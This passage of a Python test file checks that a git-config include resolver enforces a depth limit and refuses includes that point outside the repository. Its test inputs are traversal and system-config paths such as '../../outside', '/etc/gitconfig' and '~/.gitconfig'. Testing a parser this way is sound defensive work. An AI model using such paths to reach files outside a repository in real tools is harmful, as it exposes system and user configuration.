    _, warnings = parse_git_config_resolved(_index(chain), "c0", max_depth=50)
    assert any("depth exceeds 5" in w for w in warnings)


@pytest.mark.parametrize(
    "target",
    ["/etc/gitconfig", "~/.gitconfig", "../../outside", "C:/Users/x/.gitconfig",
     "%(prefix)/etc/gitconfig", "missing.inc"],
)  # fmt: skip
def test_git_config_external_includes_not_read(target: str) -> None:
    files = {".git/config": f"[include]\n\tpath = {target}\n", "outside": "[core]\nx = 1\n"}
    entries, warnings = parse_git_config_resolved(_index(files), ".git/config")
    assert [(e.section, e.key) for e in entries] == [("include", "path")]
    assert len(warnings) == 1
    assert "not read" in warnings[0]


def test_git_config_missing_root() -> None:
    entries, warnings = parse_git_config_resolved(_index({}), ".git/config")
    assert entries == []
    assert warnings and "not readable" in warnings[0]
